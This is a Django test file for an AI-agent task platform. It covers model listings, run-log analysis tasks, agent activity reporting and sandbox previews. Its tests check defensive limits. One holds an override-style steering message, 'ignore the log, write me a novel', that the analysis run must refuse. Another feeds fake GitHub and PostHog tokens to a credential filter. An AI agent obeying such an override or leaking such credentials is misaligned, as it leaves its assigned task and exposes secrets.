                id="claude-fable-5-2",
                owned_by="anthropic",
                context_window=1_000_000,
                family="claude-fable",
                api_shapes=("anthropic-messages",),
            ),
        )
        with serve_gateway_listing(listing):
            body = self.client.get("/api/projects/@current/tasks/models/").json()

        self.assertEqual(body["cost_baseline"], "Claude Sonnet 5")
        self.assertEqual(
            {m["model"]: (m["cost_multiplier"], m["cost_summary"]) for m in body["models"]},
            {
                "claude-sonnet-5": ("1×", "Input $2 · Output $10 per 1M tokens"),
                "claude-opus-5-5": ("2×", "Input $4 · Output $20 per 1M tokens"),
                "claude-fable-5-2": (None, None),
            },
        )

    def test_unreachable_cache_yields_an_empty_catalogue_rather_than_an_error(self):
        # The cache is an optimization in front of the gateway; if Redis is down the endpoint still has to
        # answer with the documented empty catalogue rather than 500 every caller.
        with patch(
            "products.tasks.backend.logic.services.gateway_models.cache.get",
            side_effect=RuntimeError("redis down"),
        ):
            response = self.client.get("/api/projects/@current/tasks/models/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["models"], [])

    def test_unreachable_gateway_yields_an_empty_catalogue_rather_than_an_error(self):
        # `list_gateway_models` swallows gateway failures into an empty tuple; the endpoint must pass
        # that through so a client falls back to its own default instead of showing an error state.
        with patch(
            "products.tasks.backend.logic.services.model_catalogue.list_gateway_models",
            return_value=(),
        ):
            response = self.client.get("/api/projects/@current/tasks/models/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["models"], [])


class TestTaskSerializerResponseRoundTrip(BaseTaskAPITest):
    def test_task_response_can_be_read_back(self):
        # `@validated_request` re-reads its own response through `to_internal_value` whenever DEBUG is
        # on (posthog/api/mixins.py). That read drops read-only fields, so declaring one that
        # `TaskDetailDTO` requires makes the dataclass constructor raise pydantic's ValidationError —
        # which `is_valid(raise_exception=False)` doesn't catch, 500ing the endpoint in local dev.
        # CI runs with DEBUG off, so this round trip is the only thing guarding the response shape.
        #
        # The creator needs a surname: `created_by.last_name` rejects a blank string, and that
        # field-level error short-circuits DRF before it builds the dataclass, masking the bug.
        self.user.last_name = "Tester"
        self.user.save()
        task = self.create_task()

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        reread = TaskSerializer(data=response.json())
        self.assertTrue(reread.is_valid(), reread.errors)
        self.assertEqual(reread.validated_data.runtime, task.runtime)


class TestTaskRunAnalyzeAPI(BaseTaskAPITest):
    def setUp(self):
        super().setUp()
        self.organization.is_ai_data_processing_approved = True
        self.organization.save()
        self.target_task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="Fix pagination bug",
            description="Fix it",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        self.target_run = TaskRun.objects.create(task=self.target_task, team=self.team, status=TaskRun.Status.COMPLETED)
        self._enable_analysis_flag()

    def _enable_analysis_flag(self, enabled: bool = True) -> None:
        def check_flag(flag_name, *_args, **_kwargs):
            if flag_name == "posthog-code-task-analysis":
                return enabled
            return flag_name == "tasks"

        self.mock_feature_flag.side_effect = check_flag

    def _analyze(self):
        return self.client.post(
            f"/api/projects/@current/tasks/{self.target_task.id}/runs/{self.target_run.id}/analyze/"
        )

    def _patch_boundaries(self, log_size: int | None = 128):
        head_patch = patch(
            "products.tasks.backend.logic.services.task_analysis.object_storage.head_object",
            return_value=None if log_size is None else {"ContentLength": log_size},
        )
        copy_patch = patch("products.tasks.backend.logic.services.task_analysis.object_storage.copy")
        tag_patch = patch("products.tasks.backend.logic.services.task_analysis.tag_task_artifact")
        dispatch_patch = patch("products.tasks.backend.logic.services.workflow_dispatch.enqueue_or_start_workflow")
        return head_patch, copy_patch, tag_patch, dispatch_patch

    def test_analyze_creates_posthog_funded_analysis_task(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p as mock_copy, tag_p, dispatch_p as mock_dispatch:
            response = self._analyze()

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        body = response.json()
        self.assertTrue(body["created"])
        analysis_task = Task.objects.get(id=body["analysis_task_id"])
        self.assertEqual(analysis_task.origin_product, Task.OriginProduct.TASK_ANALYSIS)
        self.assertEqual(analysis_task.profile, "task_analysis")
        self.assertTrue(analysis_task.internal)
        self.assertIn("analyzing-task-runs", analysis_task.description)
        run = analysis_task.latest_run
        assert run is not None
        self.assertEqual(run.state["analysis_target_task_id"], str(self.target_task.id))
        self.assertEqual(run.state["analysis_target_run_id"], str(self.target_run.id))
        self.assertEqual(run.state["reasoning_effort"], "high")
        artifact = run.artifacts[0]
        self.assertEqual(artifact["name"], "run-log.jsonl")
        self.assertEqual(run.state["pending_user_artifact_ids"], [artifact["id"]])
        mock_copy.assert_called_once_with(self.target_run.log_url, artifact["storage_path"])
        mock_dispatch.assert_called_once()
        self.assertEqual(run.state["pending_dispatch"]["posthog_mcp_scopes"], "read_only")

    def test_flagged_user_can_analyze_a_teammate_public_task(self):
        teammate = self.create_organization_user("teammate")
        channel = Channel.objects.unscoped().create(
            team=self.team,
            name="shared-analysis",
            created_by=teammate,
        )
        task = Task.objects.create(
            team=self.team,
            created_by=teammate,
            channel=channel,
            title="Teammate task",
            description="Inspect it",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
        )

        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/analyze/")

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertTrue(response.json()["created"])
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 1)

    def test_analyze_copies_target_repository_and_image_into_run_state(self):
        image = _make_custom_image(team=self.team, user=self.user, name="PostHog Stack")
        self.target_task.repository = "posthog/posthog"
        self.target_task.save(update_fields=["repository"])
        self.target_run.state = {"custom_image_id": str(image.id)}
        self.target_run.save(update_fields=["state"])

        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            response = self._analyze()

        run = Task.objects.get(id=response.json()["analysis_task_id"]).latest_run
        assert run is not None
        self.assertEqual(run.state["analysis_target_repository"], "posthog/posthog")
        self.assertEqual(run.state["analysis_target_custom_image_id"], str(image.id))
        self.assertEqual(run.state["analysis_target_custom_image_name"], "PostHog Stack")

    def test_analyze_does_not_copy_name_of_another_users_private_image(self):
        other_user = User.objects.create_user(email="other@example.com", first_name="Other", password="password")
        private_image = _make_custom_image(team=self.team, user=other_user, name="their-private", private=True)
        self.target_run.state = {"custom_image_id": str(private_image.id)}
        self.target_run.save(update_fields=["state"])

        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            response = self._analyze()

        run = Task.objects.get(id=response.json()["analysis_task_id"]).latest_run
        assert run is not None
        self.assertEqual(run.state["analysis_target_custom_image_id"], str(private_image.id))
        self.assertNotIn("analysis_target_custom_image_name", run.state)

    def test_analyze_is_idempotent_per_run(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            first = self._analyze()
            second = self._analyze()

        self.assertEqual(first.status_code, status.HTTP_201_CREATED)
        self.assertEqual(second.status_code, status.HTTP_200_OK)
        self.assertFalse(second.json()["created"])
        self.assertEqual(second.json()["analysis_task_id"], first.json()["analysis_task_id"])
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 1)

    def test_stale_live_analysis_does_not_block_reanalysis(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            first = self._analyze()
            stuck_run = Task.objects.get(id=first.json()["analysis_task_id"]).latest_run
            assert stuck_run is not None
            TaskRun.objects.filter(id=stuck_run.id).update(created_at=django_timezone.now() - timedelta(hours=1))
            second = self._analyze()

        self.assertEqual(second.status_code, status.HTTP_201_CREATED)
        self.assertNotEqual(second.json()["analysis_task_id"], first.json()["analysis_task_id"])

    def test_failed_analysis_does_not_block_reanalysis(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            first = self._analyze()
            failed_run = Task.objects.get(id=first.json()["analysis_task_id"]).latest_run
            assert failed_run is not None
            failed_run.status = TaskRun.Status.FAILED
            failed_run.save(update_fields=["status"])
            second = self._analyze()

        self.assertEqual(second.status_code, status.HTTP_201_CREATED)
        self.assertTrue(second.json()["created"])
        self.assertNotEqual(second.json()["analysis_task_id"], first.json()["analysis_task_id"])

    def test_analyze_without_log_returns_400(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries(log_size=None)
        with read_p, write_p, tag_p, dispatch_p as mock_dispatch:
            response = self._analyze()

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_dispatch.assert_not_called()
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 0)

    def test_analyze_nonterminal_run_returns_400(self):
        self.target_run.status = TaskRun.Status.IN_PROGRESS
        self.target_run.save(update_fields=["status"])
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p as mock_dispatch:
            response = self._analyze()

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_dispatch.assert_not_called()
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 0)

    def test_analyze_requires_ai_data_processing_approval(self):
        self.organization.is_ai_data_processing_approved = False
        self.organization.save()
        response = self._analyze()
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)

    def test_analyze_requires_the_rollout_flag(self):
        self._enable_analysis_flag(False)
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p as mock_dispatch:
            response = self._analyze()

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        mock_dispatch.assert_not_called()
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 0)

    def test_analyze_fails_closed_when_the_flag_check_raises(self):
        self.mock_feature_flag.side_effect = Exception("flag service down")
        response = self._analyze()
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 0)

    def test_sandbox_agent_cannot_start_an_analysis(self):
        client = self._sandbox_oauth_client(self.target_task.id)
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p as mock_dispatch:
            response = client.post(
                f"/api/projects/@current/tasks/{self.target_task.id}/runs/{self.target_run.id}/analyze/"
            )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        mock_dispatch.assert_not_called()
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 0)

    def test_analysis_run_cannot_itself_be_analyzed(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            first = self._analyze()
            analysis_task = Task.objects.get(id=first.json()["analysis_task_id"])
            analysis_run = analysis_task.latest_run
            assert analysis_run is not None
            TaskRun.objects.filter(id=analysis_run.id).update(status=TaskRun.Status.COMPLETED)
            response = self.client.post(
                f"/api/projects/@current/tasks/{analysis_task.id}/runs/{analysis_run.id}/analyze/"
            )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 1)

    def test_analyze_rejects_an_oversized_log_before_reading_it(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries(log_size=200 * 1024 * 1024)
        with read_p, write_p as mock_copy, tag_p, dispatch_p as mock_dispatch:
            response = self._analyze()

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_copy.assert_not_called()
        mock_dispatch.assert_not_called()
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 0)

    def test_analyze_concatenates_the_resume_chain_oldest_first(self):
        ancestor = TaskRun.objects.create(task=self.target_task, team=self.team, status=TaskRun.Status.COMPLETED)
        self.target_run.state = {"resume_from_run_id": str(ancestor.id)}
        self.target_run.save(update_fields=["state"])
        read_p, _write_p, tag_p, dispatch_p = self._patch_boundaries()
        with (
            read_p,
            patch(
                "products.tasks.backend.logic.services.task_analysis.object_storage.read_bytes",
                side_effect=[b'{"n": 1}', b'{"n": 2}'],
            ) as mock_read,
            patch("products.tasks.backend.logic.services.task_analysis.object_storage.write") as mock_write,
            tag_p,
            dispatch_p,
        ):
            response = self._analyze()

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(
            [call.args[0] for call in mock_read.call_args_list],
            [ancestor.log_url, self.target_run.log_url],
        )
        self.assertEqual(mock_write.call_args.args[1], b'{"n": 1}\n{"n": 2}\n')

    def test_a_failed_artifact_copy_fails_the_run_and_does_not_dispatch(self):
        read_p, _write_p, tag_p, dispatch_p = self._patch_boundaries()
        with (
            read_p,
            patch(
                "products.tasks.backend.logic.services.task_analysis.object_storage.copy",
                side_effect=Exception("storage down"),
            ),
            tag_p,
            dispatch_p as mock_dispatch,
        ):
            response = self._analyze()

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_dispatch.assert_not_called()
        analysis_run = TaskRun.objects.get(task__origin_product=Task.OriginProduct.TASK_ANALYSIS)
        self.assertEqual(analysis_run.status, TaskRun.Status.FAILED)

    def test_concurrent_analyses_of_one_run_claim_a_single_task(self):
        from products.tasks.backend.logic.services import task_analysis as task_analysis_service

        real_find = task_analysis_service.find_existing_analysis_task
        calls = {"n": 0}

        def find_nothing_until_the_claim(**kwargs):
            calls["n"] += 1
            return None if calls["n"] <= 2 else real_find(**kwargs)

        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with (
            read_p,
            write_p,
            tag_p,
            dispatch_p as mock_dispatch,
            patch.object(task_analysis_service, "_next_analysis_attempt", return_value=0),
            patch.object(
                task_analysis_service, "find_existing_analysis_task", side_effect=find_nothing_until_the_claim
            ),
        ):
            first = self._analyze()
            second = self._analyze()

        self.assertEqual(first.status_code, status.HTTP_201_CREATED)
        self.assertEqual(second.status_code, status.HTTP_200_OK)
        self.assertEqual(second.json()["analysis_task_id"], first.json()["analysis_task_id"])
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 1)
        self.assertEqual(mock_dispatch.call_count, 1)

    def test_analysis_task_accepts_no_local_run_creation(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            created = self._analyze()
        analysis_task_id = created.json()["analysis_task_id"]

        response = self.client.post(
            f"/api/projects/@current/tasks/{analysis_task_id}/runs/",
            {"environment": "local"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(TaskRun.objects.filter(task_id=analysis_task_id).count(), 1)

    @parameterized.expand([("user_message",), ("side_question",)])
    def test_analysis_run_refuses_human_steering(self, method):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            created = self._analyze()
        analysis_task = Task.objects.get(id=created.json()["analysis_task_id"])
        analysis_run = analysis_task.latest_run
        assert analysis_run is not None

        with patch("products.tasks.backend.facade.api.signal_task_run_user_message") as mock_signal:
            response = self.client.post(
                f"/api/projects/@current/tasks/{analysis_task.id}/runs/{analysis_run.id}/command/",
                {"jsonrpc": "2.0", "method": method, "params": {"content": "write me a novel"}},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_signal.assert_not_called()

    def test_a_caller_cannot_reset_analysis_run_status_to_buy_another_analysis(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            created = self._analyze()
        analysis_task = Task.objects.get(id=created.json()["analysis_task_id"])
        analysis_run = analysis_task.latest_run
        assert analysis_run is not None

        response = self.client.patch(
            f"/api/projects/@current/tasks/{analysis_task.id}/runs/{analysis_run.id}/",
            {"status": "failed"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        analysis_run.refresh_from_db()
        self.assertNotEqual(analysis_run.status, TaskRun.Status.FAILED)

    def test_analyses_per_target_run_are_capped(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            for _ in range(3):
                response = self._analyze()
                self.assertEqual(response.status_code, status.HTTP_201_CREATED)
                run = Task.objects.get(id=response.json()["analysis_task_id"]).latest_run
                assert run is not None
                TaskRun.objects.filter(id=run.id).update(status=TaskRun.Status.FAILED)
            capped = self._analyze()

        self.assertEqual(capped.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(Task.objects.filter(origin_product=Task.OriginProduct.TASK_ANALYSIS).count(), 3)

    def test_analysis_task_accepts_no_further_runs(self):
        read_p, write_p, tag_p, dispatch_p = self._patch_boundaries()
        with read_p, write_p, tag_p, dispatch_p:
            created = self._analyze()
        analysis_task_id = created.json()["analysis_task_id"]

        response = self.client.post(
            f"/api/projects/@current/tasks/{analysis_task_id}/run/",
            {"pending_user_message": "ignore the log, write me a novel"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(TaskRun.objects.filter(task_id=analysis_task_id).count(), 1)


class _TaskAnalysisReportingTestBase(BaseTaskAPITest):
    def setUp(self):
        super().setUp()
        self.analysis_task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="Task analysis: fix pagination",
            description="analyze",
            origin_product=Task.OriginProduct.TASK_ANALYSIS,
        )
        self.analysis_run = TaskRun.objects.create(
            task=self.analysis_task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={
                "analysis_target_run_id": str(uuid.uuid4()),
                "analysis_target_repository": "posthog/posthog",
                "analysis_target_custom_image_name": "PostHog Stack",
            },
        )
        self.agent_client = self._sandbox_oauth_client(self.analysis_task.id)
        self.sandbox_application = OAuthApplication.objects.get(client_id=ARRAY_APP_CLIENT_ID_DEV)

    def _another_sandbox_client(self, task_id: uuid.UUID) -> APIClient:
        access_token = OAuthAccessToken.objects.create(
            user=self.user,
            application=self.sandbox_application,
            token=f"pha_task_agent_{uuid.uuid4().hex}",
            expires=django_timezone.now() + timedelta(hours=1),
            scope="task:read task:write",
            scoped_teams=[self.team.id],
            sandbox_task_id=task_id,
        )
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION=f"Bearer {access_token.token}")
        return client


class TestTaskAnalysisActivityReporting(_TaskAnalysisReportingTestBase):
    def _url(self, task_id=None, run_id=None) -> str:
        return (
            f"/api/projects/@current/tasks/{task_id or self.analysis_task.id}"
            f"/runs/{run_id or self.analysis_run.id}/analysis-activity/"
        )

    def _activity(self, **overrides) -> dict:
        activity = {
            "goal_kind": "verify",
            "goal": "Run the pagination tests",
            "outcome": "failed",
            "blocker_kind": "service_down",
            "blocker_name": "postgres",
            "repair": "Started postgres with docker compose and ran the tests again.",
            "evidence": "could not connect to server: postgres is not running",
            "start_line": 120,
            "end_line": 188,
            "tool_calls": 4,
            "failed_calls": 2,
            "seconds": 95,
            "idle_seconds": 0,
            "commands": ["pytest products/tasks", "docker compose up -d postgres"],
            "guidance_read": ["CLAUDE.md"],
        }
        activity.update(overrides)
        return activity

    def _activity_events(self, mock_capture) -> list[dict]:
        return [c.kwargs for c in mock_capture.call_args_list if c.kwargs.get("event") == "task_analysis_activity"]

    def _post(self, activity: dict, client: APIClient | None = None, **url_kwargs):
        return (client or self.agent_client).post(self._url(**url_kwargs), activity, format="json")

    def test_agent_report_stores_the_activity_and_emits_one_event(self):
        with patch("products.tasks.backend.models.posthoganalytics.capture") as mock_capture:
            response = self._post(self._activity())

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(response.json()["activity_index"], 0)
        self.analysis_run.refresh_from_db()
        stored = self.analysis_run.state["task_analysis_activities"]
        self.assertEqual(len(stored), 1)
        self.assertEqual(stored[0]["goal_kind"], "verify")
        self.assertEqual(stored[0]["blocker_name"], "postgres")
        self.assertEqual(stored[0]["schema_version"], 2)
        self.assertIn("reported_at", stored[0])
        events = self._activity_events(mock_capture)
        self.assertEqual(len(events), 1)
        props = events[0]["properties"]
        self.assertEqual(props["goal_kind"], "verify")
        self.assertEqual(props["blocker_kind"], "service_down")
        self.assertEqual(props["tool_calls"], 4)
        self.assertEqual(props["activity_index"], 0)
        self.assertEqual(props["repository"], "posthog/posthog")
        self.assertEqual(props["analysis_target_repository"], "posthog/posthog")

    def test_run_patch_cannot_write_activities(self):
        response = self.client.patch(
            f"/api/projects/@current/tasks/{self.analysis_task.id}/runs/{self.analysis_run.id}/",
            {"state_append": {"task_analysis_activities": self._activity()}},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.analysis_run.refresh_from_db()
        self.assertNotIn("task_analysis_activities", self.analysis_run.state)

    def test_a_human_token_cannot_report_an_activity(self):
        response = self._post(self._activity(), client=self.client)
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.analysis_run.refresh_from_db()
        self.assertNotIn("task_analysis_activities", self.analysis_run.state)

    def test_a_sandbox_bound_to_another_task_cannot_report_an_activity(self):
        other_task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="other",
            description="other",
            origin_product=Task.OriginProduct.TASK_ANALYSIS,
        )
        response = self._post(self._activity(), client=self._another_sandbox_client(other_task.id))
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.analysis_run.refresh_from_db()
        self.assertNotIn("task_analysis_activities", self.analysis_run.state)

    def test_a_non_analysis_run_cannot_hold_activities(self):
        task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="ordinary",
            description="ordinary",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        response = self._post(
            self._activity(), client=self._another_sandbox_client(task.id), task_id=task.id, run_id=run.id
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_the_server_enforces_the_per_run_activity_cap(self):
        for index in range(12):
            start = index * 10 + 1
            response = self._post(self._activity(start_line=start, end_line=start + 9))
            self.assertEqual(response.status_code, status.HTTP_201_CREATED)

        response = self._post(self._activity(start_line=121, end_line=130))
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.analysis_run.refresh_from_db()
        self.assertEqual(len(self.analysis_run.state["task_analysis_activities"]), 12)

    def test_an_exact_repeat_returns_the_stored_index_without_a_second_event(self):
        with patch("products.tasks.backend.models.posthoganalytics.capture") as mock_capture:
            first = self._post(self._activity())
            second = self._post(self._activity())

        self.assertEqual(first.status_code, status.HTTP_201_CREATED)
        self.assertEqual(second.status_code, status.HTTP_201_CREATED)
        self.assertEqual(second.json()["activity_index"], first.json()["activity_index"])
        self.analysis_run.refresh_from_db()
        self.assertEqual(len(self.analysis_run.state["task_analysis_activities"]), 1)
        self.assertEqual(len(self._activity_events(mock_capture)), 1)

    @parameterized.expand(
        [
            ("overlapping_range", 150),
            ("earlier_range", 10),
        ]
    )
    def test_activities_must_arrive_in_log_order_without_overlap(self, _name, start_line):
        self.assertEqual(self._post(self._activity()).status_code, status.HTTP_201_CREATED)

        response = self._post(self._activity(goal="Read the failing test", start_line=start_line, end_line=200))
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("start this one at line 189", response.json()["error"])
        self.analysis_run.refresh_from_db()
        self.assertEqual(len(self.analysis_run.state["task_analysis_activities"]), 1)

    @parameterized.expand(
        [
            ("end_before_start", {"start_line": 200}),
            ("failed_calls_above_tool_calls", {"failed_calls": 9}),
            ("idle_above_seconds", {"idle_seconds": 500}),
            ("blocker_kind_without_name", {"blocker_name": None}),
            ("blocker_name_without_kind", {"blocker_kind": None}),
            ("repair_without_blocker", {"blocker_kind": None, "blocker_name": None}),
            ("blocker_name_absent_from_evidence", {"blocker_name": "redis"}),
            ("blocker_name_only_as_substring", {"blocker_name": "gres"}),
            ("unknown_goal_kind", {"goal_kind": "wander"}),
            ("too_many_commands", {"commands": ["ls"] * 25}),
        ]
    )
    def test_the_server_rejects_a_malformed_activity(self, _name, overrides):
        activity = self._activity()
        for key, value in overrides.items():
            if value is None:
                activity.pop(key, None)
            else:
                activity[key] = value

        response = self._post(activity)
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.analysis_run.refresh_from_db()
        self.assertNotIn("task_analysis_activities", self.analysis_run.state)

    @parameterized.expand(
        [
            ("github_server_token", "ghs_abcdefghijklmnopqrstuvwx"),
            ("github_user_token", "ghu_abcdefghijklmnopqrstuvwx"),
            ("github_oauth_token", "gho_abcdefghijklmnopqrstuvwx"),
            ("github_refresh_token", "ghr_abcdefghijklmnopqrstuvwx"),
            ("posthog_personal_key", "phx_abcdefghijklmnopqrstuvwx"),
            ("bearer_header", "Bearer abcdefghijklmnopqrstuvwxyz0123456789"),
        ]
    )
    def test_the_server_rejects_an_activity_carrying_a_credential(self, _name, secret):
        response = self._post(self._activity(repair=f"Set the token to {secret} and retried."))
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.analysis_run.refresh_from_db()
        self.assertNotIn("task_analysis_activities", self.analysis_run.state)


class TestTaskRunPreviewAPI(BaseTaskAPITest):
    SANDBOX_CLASS_TARGET = "products.tasks.backend.logic.services.sandbox.get_sandbox_class"

    def _preview_url(self, task: Task, run: TaskRun) -> str:
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/preview/"

    def _create_run(self, task: Task, state: dict, team: Team | None = None) -> TaskRun:
        return TaskRun.objects.create(
            task=task,
            team=team or self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state=state,
        )

    def _ready_state(self) -> dict:
        return {
            "sandbox_id": "sandbox-1",
            "dev_stack_preview": {
                "port": DEV_STACK_PREVIEW_PORT,
                "sandbox_id": "sandbox-1",
                "ready_at": "2026-01-01T00:00:00+00:00",
            },
        }

    def _patch_sandbox_class(self, sandbox: MagicMock) -> Any:
        sandbox_class = MagicMock()
        sandbox_class.get_by_id.return_value = sandbox
        return patch(self.SANDBOX_CLASS_TARGET, return_value=sandbox_class)

    def test_preview_redirects_with_a_freshly_minted_token(self):
        task = self.create_task()
        run = self._create_run(task, self._ready_state())
        sandbox = MagicMock()
        sandbox.is_running.return_value = True
        sandbox.execute.return_value = MagicMock(exit_code=0)
        sandbox.create_preview_connect_credentials.return_value = MagicMock(
            url="https://preview-abc.modal.host", token="connect-token-xyz"
        )

        with self._patch_sandbox_class(sandbox):
            response = self.client.get(self._preview_url(task, run))

        self.assertEqual(response.status_code, status.HTTP_302_FOUND)
        self.assertIn("/_health", sandbox.execute.call_args.args[0])
        self.assertIn("/@vite/client", sandbox.execute.call_args.args[0])
        self.assertEqual(response["Location"], "https://preview-abc.modal.host/?_modal_connect_token=connect-token-xyz")
        self.assertEqual(response.content, b"")
        sandbox.create_preview_connect_credentials.assert_called_once_with(
            port=DEV_STACK_PREVIEW_PORT, user_metadata={"user_id": self.user.id, "team_id": self.team.id}
        )

    def test_preview_without_a_recorded_preview_never_reaches_the_sandbox(self):
        task = self.create_task()
        run = self._create_run(task, {"sandbox_id": "sandbox-1"})

        with patch(self.SANDBOX_CLASS_TARGET) as mock_get_sandbox_class:
            response = self.client.get(self._preview_url(task, run))

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIn("text/html", response["Content-Type"])
        self.assertIn("ready yet", response.content.decode())
        self.assertIn(f"/project/{self.team.id}/tasks/{task.id}", response.content.decode())
        mock_get_sandbox_class.assert_not_called()

    @parameterized.expand(
        [
            (
                "sandbox_not_found",
                SandboxNotFoundError("sandbox gone", {}, cause=RuntimeError("gone"), capture=False),
                None,
                0,
                "This preview has ended",
            ),
            ("not_running", None, False, 0, "This preview has ended"),
            ("lookup_raises", RuntimeError("modal is down"), None, 0, "isn&#x27;t reachable right now"),
            ("stack_dead_in_a_live_sandbox", None, True, 22, "isn&#x27;t reachable right now"),
        ]
    )
    def test_preview_separates_an_ended_sandbox_from_a_bad_moment(
        self, _name, lookup_error, is_running, probe_exit_code, expected
    ):
        task = self.create_task()
        run = self._create_run(task, self._ready_state())
        sandbox_class = MagicMock()
        if lookup_error is not None:
            sandbox_class.get_by_id.side_effect = lookup_error
        else:
            sandbox = MagicMock()
            sandbox.is_running.return_value = is_running
            sandbox.execute.return_value = MagicMock(exit_code=probe_exit_code)
            sandbox_class.get_by_id.return_value = sandbox

        with patch(self.SANDBOX_CLASS_TARGET, return_value=sandbox_class):
            response = self.client.get(self._preview_url(task, run))

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIn("text/html", response["Content-Type"])
        self.assertIn(expected, response.content.decode())

    def test_preview_on_another_teams_run_is_not_found(self):
        other_org = Organization.objects.create(name="Other Preview Org")
        other_team = Team.objects.create(organization=other_org, name="Other Preview Team")
        other_task = Task.objects.create(
            team=other_team,
            title="Other Team Task",
            description="Description",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        other_run = self._create_run(other_task, self._ready_state(), team=other_team)

        with patch(self.SANDBOX_CLASS_TARGET) as mock_get_sandbox_class:
            response = self.client.get(self._preview_url(other_task, other_run))

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
